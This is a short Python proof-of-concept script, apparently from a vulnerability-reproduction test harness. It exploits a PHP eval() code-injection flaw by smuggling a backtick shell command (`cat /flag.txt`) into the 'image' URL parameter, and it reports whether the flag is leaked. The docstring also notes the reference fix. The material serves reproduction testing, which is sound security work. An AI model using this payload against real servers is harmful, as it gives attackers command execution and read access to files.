"""Variant (class: PHP code injection via eval(), CWE-95/94) - backtick shell execution.

Same sink and entry point, using PHP's backtick (``shell_exec``) operator concatenated into the
echoed output: the evaluated source becomes ``echo '<img src="' . `cat /flag.txt` . '">';``. It is a
third distinct execution primitive reached through the same injected ``eval`` and reads the flag
into the response. The reference fix removes the ``eval`` entirely and echoes the value with
``htmlspecialchars``, so no payload is evaluated.

Contract: as ``poc_target.py``.
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")

# eval sees: echo '<img src="' . `cat /flag.txt` . '">';   (backtick = shell_exec)
PAYLOAD = "'.`cat /flag.txt`.'"

url = base + "/index.php?image=" + urllib.parse.quote(PAYLOAD, safe="")
try:
    body = urllib.request.urlopen(url, timeout=25).read().decode("utf-8", "replace")  # noqa: S310
except urllib.error.HTTPError as exc:
    body = exc.read().decode("utf-8", "replace")
except Exception:  # noqa: BLE001
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
